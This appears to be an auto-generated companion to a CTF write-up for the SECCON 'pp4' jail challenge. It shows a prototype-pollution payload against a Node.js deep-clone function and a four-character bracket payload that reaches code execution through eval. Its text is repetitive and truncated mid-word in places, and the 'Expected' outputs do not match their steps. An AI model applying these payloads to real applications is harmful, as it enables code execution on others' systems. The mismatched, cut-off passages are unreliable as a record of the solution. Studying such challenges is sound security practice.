# pp4

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-88CB4511FDA36C13`
> Repository: justcatthefish/ctf-writeups
> Original path: 2024-11-23-Seccon-Quals13/jail_pp4.md
> Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2024-11-23-Seccon-Quals13/jail_pp4.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `prototype_pollution`
**Platform:** 2024 11 23 Seccon Quals 13
**Difficulty:** 

## Description

The challenge involved a Node.js script running on the organizer's infra in a container which also housed a file containing the flag. The script did the following things: 1. Accepted a JSON string, which it parsed with JSON.parse and then it deep-cloned it using a homegrown clone function 2. Accepted JavaScript code which then it executed in the same script using eval. The code could only use 4 distinct characters.

## Concept

The challenge involved a Node.js script running on the organizer's infra in a container which also housed a file containing the flag. The script did the following things: 1. Accepted a JSON string, which it parsed with JSON.parse and then it deep-cloned it using a homegrown clone function 2. Accepted JavaScript code which then it executed in the same script using eval. The code could only use 4 distinct characters.

## Objective

Reproduce the documented solution for pp4 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Our solution
- Our solution (command 2)
- Our solution (command 3)

## Tools

netcat, strings, file

## Phases

### exploitation: Our solution

After viewing the source code of the script we quickly noticed that the flaw lies in the clone function. It does not check the key for "prototype" or "proto". This means it is vulnerable to prototype pollution. And the other part of the script reminded us of JSFuck. The only problem is that JSFuck uses 6 characters (two more than were allowed in the task). That being said the JSFuck homepage includes a handy cheatsheet of strings it uses to encode different things: false => ![] true => !![] unde

```js
const clone = (target, result = {}) => {
  for (const [key, value] of Object.entries(target)) {
    if (value && typeof value == "object") {
      if (!(key in result)) result[key] = {};
      clone(value, result[key]);
    } else {
      result[key] = value;
    }
  }
  return result;
};
```

**Expected:** [][[][[][[][[]]]][[][[]]]][[][[][[][[]]]][[][[][[]]]]]([][[][[]]])()
...
[][[][[][[][[]]]][[][[]]]][[][[][[][[]]]][[][[][[]]]]]([][[][[]]])()

### exploitation: Our solution (command 2)

After viewing the source code of the script we quickly noticed that the flaw lies in the clone function. It does not check the key for "prototype" or "proto". This means it is vulnerable to prototype pollution. And the other part of the script reminded us of JSFuck. The only problem is that JSFuck uses 6 characters (two more than were allowed in the task). That being said the JSFuck homepage includes a handy cheatsheet of strings it uses to encode different things: false => ![] true => !![] unde

```js
(async () => {
// Step 1: Prototype Pollution

    const json = `{
        "__proto__": {
            "undefined": "filter"
        }
    }`
  console.log(clone(JSON.parse(json)));

  // Step 2: JSF**k with 4 characters

   const undef = `[][[]]`;
   const filterStr = `[][${undef}]`;
   const code = `${filterStr}`;
  if (new Set(code).size > 4) {
    console.log("Too many :(");
    return;
  }
  console.log("result", eval(code));
})().finally(() => rl.close());
```

**Expected:** [][[][[][[][[]]]][[][[]]]][[][[][[][[]]]][[][[][[]]]]]([][[][[]]])()
...
[][[][[][[][[]]]][[][[]]]][[][[][[][[]]]][[][[][[]]]]]([][[][[]]])()

### exploitation: Our solution (command 3)

After viewing the source code of the script we quickly noticed that the flaw lies in the clone function. It does not check the key for "prototype" or "proto". This means it is vulnerable to prototype pollution. And the other part of the script reminded us of JSFuck. The only problem is that JSFuck uses 6 characters (two more than were allowed in the task). That being said the JSFuck homepage includes a handy cheatsheet of strings it uses to encode different things: false => ![] true => !![] unde

```js
(async () => {
// Step 1: Prototype Pollution

    const json = `{
        "__proto__": {
            "undefined": "filter",
            "filter": "constructor"
        }
    }`
  console.log(clone(JSON.parse(json)));

  // Step 2: JSF**k with 4 characters

   const undef = `[][[]]`;
   const filterStr = `[][${undef}]`;
   const constructorStr = `[][${filterStr}]`;
   const code = `${constructorStr}`;
  if (new Set(code).size > 4) {
    console.log("Too many :(");
    return;
  }
  console.log("result", eval(code));
})().finally(() => rl.close());
```

**Expected:** [][[][[][[][[]]]][[][[]]]][[][[][[][[]]]][[][[][[]]]]]([][[][[]]])()
...
[][[][[][[][[]]]][[][[]]]][[][[][[][[]]]][[][[][[]]]]]([][[][[]]])()

## Source

- Repository: `justcatthefish/ctf-writeups`
- Path: `2024-11-23-Seccon-Quals13/jail_pp4.md`
- Commit: `a4f88dd9865412f41b1981fa88e5893db01e20cc`
- URL: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2024-11-23-Seccon-Quals13/jail_pp4.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
